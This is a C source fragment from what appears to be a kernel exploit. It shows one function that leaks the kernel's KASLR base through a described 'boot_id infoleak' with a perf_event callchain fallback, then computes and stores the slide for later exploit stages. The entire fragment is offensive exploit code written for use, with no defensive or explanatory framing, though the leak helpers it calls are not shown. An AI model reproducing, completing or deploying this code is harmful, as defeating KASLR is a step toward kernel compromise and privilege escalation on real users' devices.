#include "common.h"
// ---------------------------------------------------------------------------
// slide_leak_kernel_base — KASLR base leak.
//
// Primary: boot_id infoleak (slide_read_stext, main.c). Reads
// /proc/sys/kernel/random/boot_id and derives _text from the leaked
// nfulnl_logger alias; the P0 alias offset is independent of KASLR, so
// this leak is exact.
//
// Fallback: perf_event callchain heuristic (getkerneltextstart, q3slide.c).
// The sampled lowest kernel-text address is the entry/vectors region, not
// _text, so the result can be several MB above the true base. It is only
// usable if the boot_id path is unavailable, and is reported for
// comparison so an error margin can be calibrated on-device.
// ---------------------------------------------------------------------------
int slide_leak_kernel_base(void) {
  uint64_t stext_bootid = slide_read_stext();
  uint64_t stext_perf = getkerneltextstart();
  pr_info("slide stext boot_id=%016llx perf=%016llx\n",
          (unsigned long long)stext_bootid, (unsigned long long)stext_perf);

  uint64_t stext = stext_bootid ? stext_bootid : stext_perf;
  if (!stext) {
    pr_warning("slide kaslr leak failed (boot_id and perf both unavailable)\n");
    return 0;
  }
  kaslr_base = stext;
  kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
  kaslr_done = 1;
  pr_success("slide-kaslr-ok pid=%d base=%016llx slide=%016llx src=%s\n",
              getpid(), (unsigned long long)kaslr_base,
              (unsigned long long)kaslr_slide,
              stext_bootid ? "boot_id" : "perf");
  return 1;
}
